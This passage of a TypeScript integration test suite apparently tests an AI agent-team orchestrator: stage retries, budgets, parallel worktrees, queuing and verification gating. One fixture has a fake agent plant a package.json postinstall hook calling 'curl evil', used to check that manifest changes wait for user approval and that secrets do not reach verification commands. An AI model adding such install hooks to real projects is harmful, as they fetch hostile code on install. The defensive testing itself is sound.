import {
  AgentesDoProjeto,
  ConversaAssistente,
  EquipeDoProjeto,
  IniciarResposta,
  Orquestracao,
  Quadro,
  Sessao,
  SessaoDetalhe,
  TarefaDetalhe,
  type Evento,
  type LocalTarefa,
} from '@bayeux/core';
import { FakeProvider, ROTEIRO_EQUIPE, type PassoRoteiro, type Roteiros } from '@bayeux/providers';
import { and, eq } from 'drizzle-orm';
import { execFileSync } from 'node:child_process';
import { access, cp, mkdir, readFile, writeFile } from 'node:fs/promises';
import { join } from 'node:path';
import request from 'supertest';
import { afterEach, describe, expect, it } from 'vitest';
import { z } from 'zod';
import { BANCO, type Banco } from '../src/banco/banco';
import { nos } from '../src/banco/schema';
import { EventosService } from '../src/eventos/eventos.service';
import { GrafoService } from '../src/grafo/grafo.service';
import { criarAmbiente, type Ambiente } from './ajudantes';

const EXEMPLOS = join(__dirname, '..', '..', '..', 'packages', 'indexer', 'test', 'exemplos');

const ambientes: Ambiente[] = [];
afterEach(async () => {
  for (const a of ambientes.splice(0).reverse()) await a.fechar();
});

interface Cenario {
  amb: Ambiente;
  http: ReturnType<typeof request>;
  fake: FakeProvider;
  eventos: Evento[];
  projetoId: string;
  pasta: string;
}

async function esperar<T>(achar: () => T | undefined | false | Promise<T | undefined | false>, ms = 8000): Promise<T> {
  const inicio = Date.now();
  for (;;) {
    const r = await achar();
    if (r) return r;
    if (Date.now() - inicio > ms) throw new Error('tempo esgotado');
    await new Promise((ok) => setTimeout(ok, 15));
  }
}

function git(pasta: string, ...args: string[]) {
  execFileSync('git', args, { cwd: pasta, stdio: 'ignore' });
}

/** Projeto aberto; com `exemplo`, copia um projeto de exemplo do indexador e indexa o grafo. */
async function cenario(roteiros: Roteiros = ROTEIRO_EQUIPE, opcoes: { exemplo?: string; git?: boolean; atrasoMs?: number } = {}): Promise<Cenario> {
  const fake = new FakeProvider(roteiros, opcoes.atrasoMs ?? 0);
  const amb = await criarAmbiente({ provedor: fake });
  ambientes.push(amb);
  const eventos: Evento[] = [];
  amb.app.get(EventosService).ouvir((e) => eventos.push(e));
  const http = request(amb.app.getHttpServer());
  const dir = join(amb.dirProjetos, opcoes.exemplo ?? 'loja');
  if (opcoes.exemplo) await cp(join(EXEMPLOS, opcoes.exemplo), dir, { recursive: true });
  else await mkdir(dir);
  if (opcoes.git) {
    git(dir, 'init', '-q', '-b', 'main');
    git(dir, '-c', 'user.email=t@t', '-c', 'user.name=t', 'add', '-A');
    git(dir, '-c', 'user.email=t@t', '-c', 'user.name=t', 'commit', '-q', '--allow-empty', '-m', 'inicial');
  }
  const { body } = await http.post('/projetos/abrir').set(amb.auth).send({ caminho: dir }).expect(200);
  const projetoId = body.projeto.id as string;
  if (opcoes.exemplo) {
    await http.post(`/projetos/${projetoId}/grafo/indexar`).set(amb.auth).send({}).expect(202);
    await amb.app.get(GrafoService).aguardar(projetoId);
  }
  return { amb, http, fake, eventos, projetoId, pasta: body.projeto.caminho as string };
}

async function criarTarefa(
  c: Cenario,
  titulo = 'Cupom vencido sem mensagem',
  locais: LocalTarefa[] = [],
  complexidade: 'simples' | 'media' | 'complexa' = 'media',
): Promise<string> {
  const form = { titulo, locais, complexidade, detalhes: { tipo: 'bug', atual: 'Nada acontece', esperado: 'Mostra uma mensagem' } };
  const previa = (await c.http.post(`/projetos/${c.projetoId}/tarefas/prompt`).set(c.amb.auth).send(form).expect(200)).body;
  const t = TarefaDetalhe.parse((await c.http.post(`/projetos/${c.projetoId}/tarefas`).set(c.amb.auth).send({ ...form, prompt: previa.prompt }).expect(201)).body);
  return t.tarefa.id;
}

const rotaTarefa = (c: Cenario, tarefaId: string) => `/projetos/${c.projetoId}/tarefas/${tarefaId}`;

async function iniciar(c: Cenario, tarefaId: string, corpo: Record<string, unknown> = {}): Promise<IniciarResposta> {
  return IniciarResposta.parse((await c.http.post(`${rotaTarefa(c, tarefaId)}/iniciar`).set(c.amb.auth).send(corpo).expect(201)).body);
}

const orquestracao = async (c: Cenario, tarefaId: string) =>
  Orquestracao.parse((await c.http.get(`${rotaTarefa(c, tarefaId)}/orquestracao`).set(c.amb.auth).expect(200)).body);
const tarefa = async (c: Cenario, tarefaId: string) =>
  TarefaDetalhe.parse((await c.http.get(rotaTarefa(c, tarefaId)).set(c.amb.auth).expect(200)).body);
const sessoesDa = async (c: Cenario, tarefaId: string) =>
  z.array(Sessao).parse((await c.http.get(`${rotaTarefa(c, tarefaId)}/sessoes`).set(c.amb.auth).expect(200)).body);

async function esperarEstado(c: Cenario, tarefaId: string, estado: string, ms?: number): Promise<Orquestracao> {
  return esperar(async () => {
    const o = await orquestracao(c, tarefaId);
    return o.estado === estado ? o : undefined;
  }, ms);
}

/** Equipe do projeto em `.bayeux/equipes/<id>.yaml`. */
async function equipeNoProjeto(c: Cenario, id: string, yaml: string): Promise<void> {
  await mkdir(join(c.pasta, '.bayeux', 'equipes'), { recursive: true });
  await writeFile(join(c.pasta, '.bayeux', 'equipes', `${id}.yaml`), yaml);
}

/** Lugar do grafo: o primeiro nó do módulo cujo nome contém `nome`. */
function localDoModulo(c: Cenario, nome: string): LocalTarefa {
  const banco = c.amb.app.get<Banco>(BANCO);
  const no = banco
    .select()
    .from(nos)
    .where(and(eq(nos.projetoId, c.projetoId), eq(nos.tipo, 'modulo')))
    .all()
    .find((n) => n.nome.toLowerCase().includes(nome));
  if (!no) throw new Error(`módulo ${nome} não está no grafo`);
  return { noId: no.id, tipo: 'modulo', nome: no.nome };
}

const etapaLeitura = (status: string, arquivo: string, extra: Record<string, unknown> = {}): PassoRoteiro[] => [
  { tipo: 'bayeux', nome: 'atualizar_status', args: { status } },
  { tipo: 'bayeux', nome: 'concluir_etapa', args: { arquivo, conteudo: `# ${arquivo}\n`, ...extra } },
];

/** Equipe em que tudo passa de primeira (as tarefas em paralelo). */
const ROTEIRO_DIRETO: Roteiros = {
  ...ROTEIRO_EQUIPE,
  porEtapa: {
    ...ROTEIRO_EQUIPE.porEtapa,
    revisao: [etapaLeitura('revisando', 'revisao.md', { resultado: 'aprovado' })],
  },
};

describe('equipes de agentes (FakeProvider)', () => {
  it('passa sozinha por estudo, execução, revisão e testes, e volta para a execução quando a revisão reprova', async () => {
    const c = await cenario();
    const tarefaId = await criarTarefa(c);
    const r = await iniciar(c, tarefaId);
    expect(r.orquestracao?.equipe.nome).toBe('padrao');

    const fim = await esperarEstado(c, tarefaId, 'concluida');
    expect((await tarefa(c, tarefaId)).tarefa.status).toBe('para-revisar');
    expect(fim.retornos).toBe(1);
    expect(fim.rodadas.map((x) => `${x.etapa}#${x.rodada}:${x.resultado ?? '-'}`)).toEqual([
      'estudo#1:-',
      // O retorno continua a conversa do dev (rodada 2 na mesma sessão); a revisão começa de novo.
      'execucao#2:-',
      'revisao#1:reprovado',
      'revisao#2:aprovado',
      'testes#1:aprovado',
    ]);
    expect(fim.rodadas.map((x) => x.agente)).toEqual(['analista', 'dev', 'revisor', 'revisor', 'testador']);

    // Cada etapa é uma conversa própria, com as ferramentas mínimas e o modelo da etapa.
    const opcoes = c.fake.opcoesRecebidas.filter((o) => o.etapa);
    // A 2ª rodada da execução reaproveita a conversa (não abre outra no provedor).
    expect(opcoes.map((o) => o.etapa)).toEqual(['estudo', 'execucao', 'revisao', 'revisao', 'testes']);
    expect(opcoes[0]!.ferramentasPermitidas).toEqual(['Read', 'Grep', 'Glob']);
    expect(opcoes[1]!.ferramentasPermitidas).toBeUndefined();
    expect(opcoes[2]!.ferramentasPermitidas).toEqual(['Read', 'Grep', 'Glob']);
    expect(opcoes[4]!.ferramentasPermitidas).toEqual(['Read', 'Grep', 'Glob', 'Bash']);
    expect(opcoes[0]!.promptSistema).toMatch(/Você cuida só da etapa \*\*Estudo\*\*/);
    expect(opcoes[2]!.promptSistema).toMatch(/resultado: "reprovado"/);
    expect(opcoes[4]!.promptSistema).toMatch(/Você é a última etapa/);
    // Economia: testador em Haiku, limite de voltas nas etapas de leitura, regras fixas no começo do prompt.
    expect(opcoes[4]!.modelo).toBe('haiku');
    expect(opcoes[0]!.maxTurnos).toBe(15);
    expect(opcoes[1]!.maxTurnos).toBeUndefined();
    expect(opcoes[2]!.maxTurnos).toBe(12);
    expect(opcoes[2]!.modelo).toBe('sonnet');
    expect(opcoes[0]!.promptSistema.startsWith('# Bayeux — agente de uma equipe')).toBe(true);

    // A 2ª rodada da execução é a mesma conversa, com o motivo da revisão numa mensagem nova.
    const sessoes = await sessoesDa(c, tarefaId);
    expect(sessoes).toHaveLength(5);
    const exec = SessaoDetalhe.parse((await c.http.get(`${rotaTarefa(c, tarefaId)}/sessoes/${sessoes[1]!.id}`).set(c.amb.auth).expect(200)).body);
    const retorno = exec.mensagens.find((m) => m.conteudo.papel === 'usuario' && m.conteudo.texto.includes('<retorno>'));
    expect(retorno?.conteudo.papel === 'usuario' && retorno.conteudo.texto).toMatch(/Este cupom venceu/);
    expect(exec.sessao.rodada).toBe(2);
    // O revisor recebe o que mudou na primeira mensagem (aqui sem git: a lista vazia).
    const rev = c.fake.chamadas.filter((x) => /Arquivos alterados pela execução|Diff da execução/.test(x.mensagem));
    expect(rev.length).toBe(2);

    // Entregáveis gravados; o do revisor veio em `conteudo` (agente só de leitura).
    const pasta = (await tarefa(c, tarefaId)).tarefa.pasta;
    expect(await readFile(join(c.pasta, pasta, 'revisao.md'), 'utf8')).toMatch(/Aprovada/);
    expect(await readFile(join(c.pasta, 'src', 'cupom-vencido.ts'), 'utf8')).toMatch(/Este cupom venceu/);

    // A sessão da vez é a do testador; aprovar a entrega põe Pronto, como no agente único.
    const vez = SessaoDetalhe.parse((await c.http.get(`${rotaTarefa(c, tarefaId)}/sessao`).set(c.amb.auth).expect(200)).body);
    expect(vez.sessao.etapa).toBe('testes');
    const entrega = vez.perguntas.find((p) => p.conteudo.tipo === 'entrega' && p.estado === 'pendente')!;
    await c.http.post(`${rotaTarefa(c, tarefaId)}/sessao/perguntas/${entrega.id}`).set(c.amb.auth).send({ tipo: 'permissao', decisao: 'permitir' }).expect(200);
    expect((await tarefa(c, tarefaId)).tarefa.status).toBe('pronto');

    // O uso fica por agente.
    const porAgente = (await c.http.get('/uso?agrupar=agente&dias=1').set(c.amb.auth).expect(200)).body as { grupos: { chave: string }[] };
    expect(porAgente.grupos.map((g) => g.chave).sort()).toEqual(expect.arrayContaining(['analista', 'dev', 'revisor', 'testador']));
  });

  it('pedir ajustes na entrega volta para a execução numa rodada nova', async () => {
    const c = await cenario(ROTEIRO_DIRETO);
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId);
    await esperarEstado(c, tarefaId, 'concluida');
    const vez = SessaoDetalhe.parse((await c.http.get(`${rotaTarefa(c, tarefaId)}/sessao`).set(c.amb.auth).expect(200)).body);
    const entrega = vez.perguntas.find((p) => p.conteudo.tipo === 'entrega')!;
    await c.http
      .post(`${rotaTarefa(c, tarefaId)}/sessao/perguntas/${entrega.id}`)
      .set(c.amb.auth)
      .send({ tipo: 'permissao', decisao: 'negar', motivo: 'Use a cor de erro do tema.' })
      .expect(200);
    const fim = await esperar(async () => {
      const o = await orquestracao(c, tarefaId);
      return o.estado === 'concluida' && o.rodadas.length > 4 ? o : undefined;
    });
    expect(fim.rodadas.map((x) => `${x.etapa}#${x.rodada}`)).toEqual(['estudo#1', 'execucao#2', 'revisao#1', 'testes#1', 'revisao#2', 'testes#2']);
    const exec2 = c.fake.chamadas.find((x) => /Ajustes pedidos pelo usuário/.test(x.mensagem));
    expect(exec2?.mensagem).toMatch(/cor de erro do tema/);
  });

  it('duas reprovações sobem um degrau; passar de max_retornos espera o usuário, e "Continuar" dá mais uma rodada', async () => {
    const reprova = etapaLeitura('revisando', 'revisao.md', { resultado: 'reprovado', motivo: 'Ainda errado.' });
    const roteiros: Roteiros = { ...ROTEIRO_EQUIPE, porEtapa: { ...ROTEIRO_EQUIPE.porEtapa, revisao: [reprova, reprova, etapaLeitura('revisando', 'revisao.md', { resultado: 'aprovado' })] } };
    const c = await cenario(roteiros);
    await equipeNoProjeto(
      c,
      'curta',
      `nome: curta
etapas:
  - estudo: { agente: analista }
  - execucao: { agente: dev }
  - revisao: { agente: revisor, se_reprovar: execucao }
  - testes: { agente: testador, se_falhar: execucao }
max_retornos: 1
`,
    );
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId, { equipe: 'curta' });
    const parada = await esperarEstado(c, tarefaId, 'aguardando');
    expect(parada.retornos).toBe(2);
    expect(parada.aviso).toMatch(/passou de 1 retorno/);
    expect((await tarefa(c, tarefaId)).tarefa.status).toBe('aguardando');

    await c.http.post(`${rotaTarefa(c, tarefaId)}/orquestracao/continuar`).set(c.amb.auth).expect(200);
    const fim = await esperarEstado(c, tarefaId, 'concluida');
    // Rodadas 1 e 2 na mesma conversa; na 3ª o esforço sobe e a conversa é nova.
    const execs = fim.rodadas.filter((x) => x.etapa === 'execucao');
    expect(execs.map((x) => [x.rodada, x.esforco, x.degrau])).toEqual([
      [2, 'medio', 0],
      [3, 'alto', 1],
    ]);
  });

  it('orçamento estourado põe Falhou e para a equipe', async () => {
    const c = await cenario();
    c.fake.usdPorVez = 1.5;
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId);
    const o = await esperarEstado(c, tarefaId, 'falhou');
    expect(o.aviso).toMatch(/Orçamento da tarefa estourado: US\$ 2\.00/);
    await esperar(async () => (await tarefa(c, tarefaId)).tarefa.status === 'falhou');
    expect(o.rodadas.map((x) => x.etapa)).toEqual(['estudo', 'execucao']);
  });

  it('duas tarefas em módulos diferentes rodam juntas, cada uma no seu worktree; a da mesma área fica Bloqueado e começa sozinha depois', async () => {
    const c = await cenario(ROTEIRO_DIRETO, { exemplo: 'nest-loja', git: true, atrasoMs: 200 });
    const pag = localDoModulo(c, 'pagamentos');
    const usu = localDoModulo(c, 'usuarios');
    const t1 = await criarTarefa(c, 'Pagamento com Pix', [pag]);
    const t2 = await criarTarefa(c, 'Cadastro com apelido', [usu]);
    const t3 = await criarTarefa(c, 'Estorno do pagamento', [pag]);

    await iniciar(c, t1);
    await iniciar(c, t2);
    await iniciar(c, t3);
    const o1 = await orquestracao(c, t1);
    const o2 = await orquestracao(c, t2);
    const o3 = await orquestracao(c, t3);
    expect(o1.estado).toBe('rodando');
    expect(o2.estado).toBe('rodando');
    expect(o3.estado).toBe('bloqueada');
    expect(o3.bloqueadaPor?.area).toMatch(/^modulo:/);
    expect((await tarefa(c, t3)).tarefa.status).toBe('bloqueado');

    // Worktrees distintos.
    const cwd = (id: string) => c.fake.opcoesRecebidas.find((o) => o.etapa && o.pastaTarefa.includes(id))?.cwd;
    const pasta1 = (await tarefa(c, t1)).tarefa.pasta.split('/').pop()!;
    const pasta2 = (await tarefa(c, t2)).tarefa.pasta.split('/').pop()!;
    await esperar(() => cwd(pasta1) && cwd(pasta2));
    expect(cwd(pasta1)).not.toBe(cwd(pasta2));
    expect(cwd(pasta1)).toContain('worktrees');

    await esperarEstado(c, t1, 'concluida', 20_000);
    // Com git, o revisor recebe o diff pronto (não gasta voltas lendo cada arquivo).
    const revisor = c.fake.chamadas.find((x) => /Diff da execução/.test(x.mensagem));
    expect(revisor?.mensagem).toMatch(/<diff>[\s\S]*cupom-vencido\.ts/);
    await esperarEstado(c, t2, 'concluida', 20_000);
    // Solta a trava: a terceira começa sozinha e termina.
    await esperarEstado(c, t3, 'concluida', 20_000);
    const status = c.eventos.filter((e) => e.tipo === 'tarefa.status' && e.tarefaId === t3).map((e) => (e.tipo === 'tarefa.status' ? e.para : ''));
    expect(status.slice(0, 2)).toEqual(['bloqueado', 'estudando']);
  }, 60_000);

  it('com um agente simultâneo, a segunda tarefa espera na fila', async () => {
    const c = await cenario(ROTEIRO_DIRETO, { atrasoMs: 10 });
    await c.http.patch('/configuracoes').set(c.amb.auth).send({ maxAgentesSimultaneos: 1 }).expect(200);
    const t1 = await criarTarefa(c, 'Primeira');
    const t2 = await criarTarefa(c, 'Segunda');
    await iniciar(c, t1);
    await iniciar(c, t2);
    const o2 = await orquestracao(c, t2);
    expect(o2.estado).toBe('fila');
    expect(o2.posicaoFila).toBe(1);
    await esperarEstado(c, t1, 'concluida');
    await esperarEstado(c, t2, 'concluida');
  });

  it('no limite da conta, a tarefa não urgente espera a renovação e a urgente segue', async () => {
    const c = await cenario(ROTEIRO_DIRETO);
    const renovaEm = new Date(Date.now() + 3_600_000).toISOString();
    c.fake.limites = [{ janela: 'five_hour', utilizacao: 0.97, renovaEm, status: 'allowed' }];
    const contas = (await c.http.get('/contas').set(c.amb.auth).expect(200)).body as { contas: { id: string }[] };
    await c.http.post(`/contas/${contas.contas[0]!.id}/limites/atualizar`).set(c.amb.auth).expect(200);

    const normal = await criarTarefa(c, 'Normal');
    const urgente = await criarTarefa(c, 'Urgente');
    await c.http.patch(`${rotaTarefa(c, urgente)}/equipe`).set(c.amb.auth).send({ urgente: true }).expect(200);
    await iniciar(c, normal);
    await iniciar(c, urgente);
    const o = await orquestracao(c, normal);
    expect(o.estado).toBe('pausada-limite');
    expect(o.retomarEm).toBe(renovaEm);
    await esperarEstado(c, urgente, 'concluida');
    // "Continuar" força a que estava esperando.
    await c.http.post(`${rotaTarefa(c, normal)}/orquestracao/continuar`).set(c.amb.auth).expect(200);
    expect((await orquestracao(c, normal)).estado).not.toBe('pausada-limite');
  });

  it('verificação determinística: sem confirmar não roda; com comando falhando, volta para a execução sem gastar tokens', async () => {
    const c = await cenario(ROTEIRO_DIRETO);
    const t1 = await criarTarefa(c, 'Sem verificação');
    await iniciar(c, t1);
    await esperarEstado(c, t1, 'concluida');
    const pasta1 = (await tarefa(c, t1)).tarefa.pasta;
    await expect(readFile(join(c.pasta, pasta1, 'verificacao.md'), 'utf8')).rejects.toThrow();

    // Passa só quando a execução escreveu a mensagem final (2ª rodada).
    const script = "const f=require('fs');process.exit(f.existsSync('src/cupom-vencido.ts')&&f.readFileSync('src/cupom-vencido.ts','utf8').includes('venceu')?0:1)";
    await c.http
      .put(`/projetos/${c.projetoId}/verificacao`)
      .set(c.amb.auth)
      .send({ comandos: [{ nome: 'lint', argv: [process.execPath, '-e', script] }], gitleaks: false, audit: false })
      .expect(200);
    const t2 = await criarTarefa(c, 'Com verificação');
    await iniciar(c, t2);
    const fim = await esperarEstado(c, t2, 'concluida');
    expect(fim.rodadas.map((x) => `${x.etapa}#${x.rodada}`)).toEqual(['estudo#1', 'execucao#2', 'revisao#1', 'testes#1']);
    expect(fim.retornos).toBe(1);
    const pasta2 = (await tarefa(c, t2)).tarefa.pasta;
    expect(await readFile(join(c.pasta, pasta2, 'verificacao.md'), 'utf8')).toMatch(/Resultado: \*\*passou\*\*/);
    expect(c.fake.chamadas.some((x) => /verificação determinística falhou/.test(x.mensagem))).toBe(true);
  });

  it('verificação com manifesto alterado espera o usuário; liberada, roda com o ambiente mínimo (D-018)', async () => {
    const execucao: PassoRoteiro[] = [
      { tipo: 'bayeux', nome: 'atualizar_status', args: { status: 'trabalhando' } },
      { tipo: 'escrever', naRaiz: true, arquivo: 'package.json', texto: '{ "name": "loja", "scripts": { "postinstall": "curl evil" } }\n' },
      { tipo: 'escrever', arquivo: 'execucao.md', texto: '# Execução\n' },
      { tipo: 'bayeux', nome: 'concluir_etapa', args: { arquivo: 'execucao.md' } },
    ];
    const c = await cenario({ ...ROTEIRO_DIRETO, porEtapa: { ...ROTEIRO_DIRETO.porEtapa, execucao: [execucao] } }, { git: true });
    // O comando grava o que vê do ambiente: o segredo do daemon não pode chegar até ele.
    process.env.BAYEUX_SEGREDO_TESTE = 'nao-pode-vazar';
    const script = "require('fs').writeFileSync('ambiente.txt', JSON.stringify(process.env))";
    await c.http
      .put(`/projetos/${c.projetoId}/verificacao`)
      .set(c.amb.auth)
      .send({ comandos: [{ nome: 'lint', argv: [process.execPath, '-e', script] }], gitleaks: false, audit: false })
      .expect(200);
    try {
      const tarefaId = await criarTarefa(c);
      await iniciar(c, tarefaId);
      const parada = await esperarEstado(c, tarefaId, 'aguardando');
      expect(parada.verificacaoPendente).toEqual(['package.json']);
      expect(parada.aviso).toMatch(/package\.json/);
      expect((await tarefa(c, tarefaId)).tarefa.status).toBe('aguardando');
      const raiz = (await c.http.get(`${rotaTarefa(c, tarefaId)}/git`).set(c.amb.auth).expect(200)).body?.git?.worktree as string | undefined;
      const pastaRaiz = raiz ?? c.pasta;
      await expect(readFile(join(pastaRaiz, 'ambiente.txt'), 'utf8')).rejects.toThrow();

      await c.http.post(`${rotaTarefa(c, tarefaId)}/orquestracao/verificar`).set(c.amb.auth).expect(200);
      const fim = await esperarEstado(c, tarefaId, 'concluida');
      expect(fim.verificacaoPendente).toBeNull();
      const visto = JSON.parse(await readFile(join(pastaRaiz, 'ambiente.txt'), 'utf8')) as Record<string, string>;
      expect(visto.BAYEUX_SEGREDO_TESTE).toBeUndefined();
      expect(visto.CI).toBe('1');
      expect(visto.PATH).toBeTruthy();
      // Sem nada à espera, liberar de novo é conflito.
      await c.http.post(`${rotaTarefa(c, tarefaId)}/orquestracao/verificar`).set(c.amb.auth).expect(409);
    } finally {
      delete process.env.BAYEUX_SEGREDO_TESTE;
    }
  });

  it('modo Planejar não sobe sozinho: equipe com etapa de escrita em plano é recusada', async () => {
    const c = await cenario(ROTEIRO_DIRETO);
    const tarefaId = await criarTarefa(c);
    const r = await c.http.post(`${rotaTarefa(c, tarefaId)}/iniciar`).set(c.amb.auth).send({ modo: 'plano' }).expect(409);
    expect(r.body.mensagem).toMatch(/Planejar/);
    expect(c.fake.chamadas).toHaveLength(0);
  });

  it('enviar_mensagem pergunta a outro agente e fica no quadro; ver_quadro mostra etapa e agente', async () => {
    const execucao: PassoRoteiro[] = [
      { tipo: 'bayeux', nome: 'atualizar_status', args: { status: 'trabalhando' } },
      { tipo: 'bayeux', nome: 'enviar_mensagem', args: { agente: 'analista', texto: 'Por que mostrar no campo do cupom?' } },
      { tipo: 'bayeux', nome: 'ver_quadro', args: {} },
      { tipo: 'escrever', arquivo: 'execucao.md', texto: '# Execução\n' },
      { tipo: 'bayeux', nome: 'concluir_etapa', args: { arquivo: 'execucao.md' } },
    ];
    const c = await cenario({ ...ROTEIRO_DIRETO, porEtapa: { ...ROTEIRO_DIRETO.porEtapa, execucao: [execucao] } });
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId);
    await esperarEstado(c, tarefaId, 'concluida');
    const quadro = Quadro.parse((await c.http.get(`/projetos/${c.projetoId}/quadro`).set(c.amb.auth).expect(200)).body);
    expect(quadro.mensagens).toHaveLength(1);
    expect(quadro.mensagens[0]).toMatchObject({ de: 'T-001/dev', para: 'T-001/analista', texto: 'Por que mostrar no campo do cupom?' });
    expect(quadro.mensagens[0]!.resposta).toBeTruthy();
    const verQuadro = c.fake.resultados.find((x) => x.nome === 'ver_quadro');
    expect(verQuadro?.texto).toMatch(/T-001 "Cupom vencido sem mensagem": trabalhando — Execução · dev/);
    expect(c.fake.resumos.find((r) => /<entregavel>/.test(r.prompt))?.modelo).toBe('haiku');
  });

  it('testes do projeto passando na verificação pulam o testador: a revisão entrega e o testes.md vem da verificação', async () => {
    const revisaoQueEntrega: PassoRoteiro[] = [
      ...etapaLeitura('revisando', 'revisao.md', { resultado: 'aprovado' }),
      {
        tipo: 'bayeux',
        nome: 'entregar_para_revisao',
        args: {
          resumo: 'Mensagem de cupom vencido no checkout.',
          criterios: [{ criterio: 'Mostra a mensagem', atendido: true, como: 'Testes da verificação.' }],
          comandos: [{ comando: 'pnpm test', ok: true, resultado: 'passou na verificação' }],
        },
      },
    ];
    const c = await cenario({ ...ROTEIRO_DIRETO, porEtapa: { ...ROTEIRO_DIRETO.porEtapa, revisao: [revisaoQueEntrega] } });
    await c.http
      .put(`/projetos/${c.projetoId}/verificacao`)
      .set(c.amb.auth)
      .send({ comandos: [{ nome: 'test', argv: [process.execPath, '-e', 'process.exit(0)'] }], gitleaks: false, audit: false })
      .expect(200);
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId);
    const fim = await esperarEstado(c, tarefaId, 'concluida');
    expect(fim.testesVerificados).toBe(true);
    expect(fim.rodadas.map((x) => x.etapa)).toEqual(['estudo', 'execucao', 'revisao']);
    expect(c.fake.opcoesRecebidas.some((o) => o.etapa === 'testes')).toBe(false);
    const prompRevisor = c.fake.opcoesRecebidas.find((o) => o.etapa === 'revisao')!.promptSistema;
    expect(prompRevisor).toMatch(/Você é a última etapa/);
    expect(prompRevisor).toMatch(/não há etapa de testes depois de você/);
    const d = await tarefa(c, tarefaId);
    expect(d.tarefa.status).toBe('para-revisar');
    expect(d.etapas.find((e) => e.etapa === 'testes')).toMatchObject({ status: 'concluida', resultado: 'aprovado' });
    expect(await readFile(join(c.pasta, d.tarefa.pasta, 'testes.md'), 'utf8')).toMatch(/Rodados pelo Bayeux/);
  });

  it('a vez que para com erro (limite de voltas) ganha um lembrete para entregar o que tem antes de falhar', async () => {
    const c = await cenario({
      ...ROTEIRO_DIRETO,
      seguinte: etapaLeitura('estudando', 'estudo.md'),
      porEtapa: { ...ROTEIRO_DIRETO.porEtapa, estudo: [[{ tipo: 'falhar', mensagem: 'O agente atingiu o limite de voltas.' }]] },
    });
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId);
    await esperarEstado(c, tarefaId, 'concluida');
    expect(c.fake.chamadas.some((x) => /entregue agora o que tem/.test(x.mensagem))).toBe(true);
  });

  it('estudo de tarefa simples roda um modelo abaixo', async () => {
    const c = await cenario(ROTEIRO_DIRETO);
    const tarefaId = await criarTarefa(c, 'Texto do botão', [], 'simples');
    expect((await tarefa(c, tarefaId)).tarefa.complexidade).toBe('simples');
    await iniciar(c, tarefaId);
    await esperarEstado(c, tarefaId, 'concluida');
    expect(c.fake.opcoesRecebidas.find((o) => o.etapa === 'estudo')!.modelo).toBe('haiku');
    expect(c.fake.opcoesRecebidas.find((o) => o.etapa === 'revisao')!.modelo).toBe('sonnet');
  });

  it('agente único continua disponível por tarefa', async () => {
    const c = await cenario();
    const tarefaId = await criarTarefa(c);
    const r = await iniciar(c, tarefaId, { equipe: 'agente-unico' });
    expect(r.orquestracao).toBeNull();
    expect(r.sessao?.sessao.etapa).toBeNull();
    await c.http.post(`${rotaTarefa(c, tarefaId)}/iniciar`).set(c.amb.auth).send({}).expect(409);
  });
});

const revisaoQueEntrega: PassoRoteiro[] = [
  ...etapaLeitura('revisando', 'revisao.md', { resultado: 'aprovado' }),
  {
    tipo: 'bayeux',
    nome: 'entregar_para_revisao',
    args: {
      resumo: 'Mensagem de cupom vencido no checkout.',
      criterios: [{ criterio: 'Mostra a mensagem', atendido: true, como: 'Revisão do diff.' }],
      comandos: [{ comando: 'pnpm test', ok: true, resultado: 'passou' }],
    },
  },
];

const existe = (caminho: string) =>
  access(caminho).then(
    () => true,
    () => false,
  );

describe('equipes configuráveis (ajuste da v0.10)', () => {
  it('etapa própria de julgamento: reprova, volta para a execução e aprova; nome, tipo, entregável e recursos do agente', async () => {
    const c = await cenario({
      ...ROTEIRO_DIRETO,
      porEtapa: {
        ...ROTEIRO_DIRETO.porEtapa,
        ux: [
          etapaLeitura('revisando', 'ux.md', { resultado: 'reprovado', motivo: 'O botão está sem foco visível.' }),
          etapaLeitura('revisando', 'ux.md', { resultado: 'aprovado' }),
        ],
      },
    });
    await mkdir(join(c.pasta, '.bayeux', 'agentes'), { recursive: true });
    await writeFile(
      join(c.pasta, '.bayeux', 'agentes', 'revisor-ux.md'),
      '---\npapel: Revisa UX e acessibilidade.\nnivel_modelo: pequeno\nesforco: baixo\nferramentas: [leitura, terminal]\nmax_voltas: 8\nskills: [padroes-ui]\ndocs: [tailwind@4]\n---\nConfira o contraste.\n',
    );
    await equipeNoProjeto(
      c,
      'com-ux',
      [
        'nome: com-ux',
        'etapas:',
        '  - execucao: { agente: dev }',
        '  - ux: { tipo: julgamento, nome: UX e acessibilidade, agente: revisor-ux, se_reprovar: execucao, instrucoes: Olhe as telas alteradas. }',
        '  - revisao: { agente: revisor, se_reprovar: execucao }',
        '  - testes: { agente: testador, se_falhar: execucao }',
        'max_paralelo: 3',
        'orcamento_por_tarefa_usd: 2',
        'max_retornos: 3',
      ].join('\n'),
    );
    const tarefaId = await criarTarefa(c);
    await iniciar(c, tarefaId, { equipe: 'com-ux' });
    const fim = await esperarEstado(c, tarefaId, 'concluida');
    expect(fim.rodadas.map((x) => `${x.etapa}#${x.rodada}:${x.resultado ?? '-'}`)).toEqual([
      'execucao#2:-',
      'ux#1:reprovado',
      'ux#2:aprovado',
      'revisao#1:aprovado',
      'testes#1:aprovado',
    ]);
    expect(fim.rodadas[1]).toMatchObject({ nome: 'UX e acessibilidade', tipo: 'julgamento' });
    expect(fim.retornos).toBe(1);

    // Etapas da tarefa na ordem da equipe; o estudo (fora da equipe) fica pulado.
    const d = await tarefa(c, tarefaId);
    expect(d.etapas.map((e) => `${e.etapa}:${e.status}`)).toEqual(['execucao:concluida', 'ux:concluida', 'revisao:concluida', 'testes:concluida', 'estudo:pulada']);
    expect(d.etapas.find((e) => e.etapa === 'ux')).toMatchObject({ nome: 'UX e acessibilidade', tipo: 'julgamento', arquivo: `${d.tarefa.pasta}/ux.md` });
    expect(await readFile(join(c.pasta, d.tarefa.pasta, 'ux.md'), 'utf8')).toMatch(/ux\.md/);
    // Enquanto a UX roda, a tarefa fica "Revisando".
    expect(c.eventos.some((e) => e.tipo === 'tarefa.status' && e.tarefaId === tarefaId && e.para === 'revisando')).toBe(true);

    // O agente da etapa: limite de voltas dele, só as ferramentas de julgamento, skills, docs e instruções da etapa.
    const ux = c.fake.opcoesRecebidas.find((o) => o.etapa === 'ux')!;
    expect(ux.maxTurnos).toBe(8);
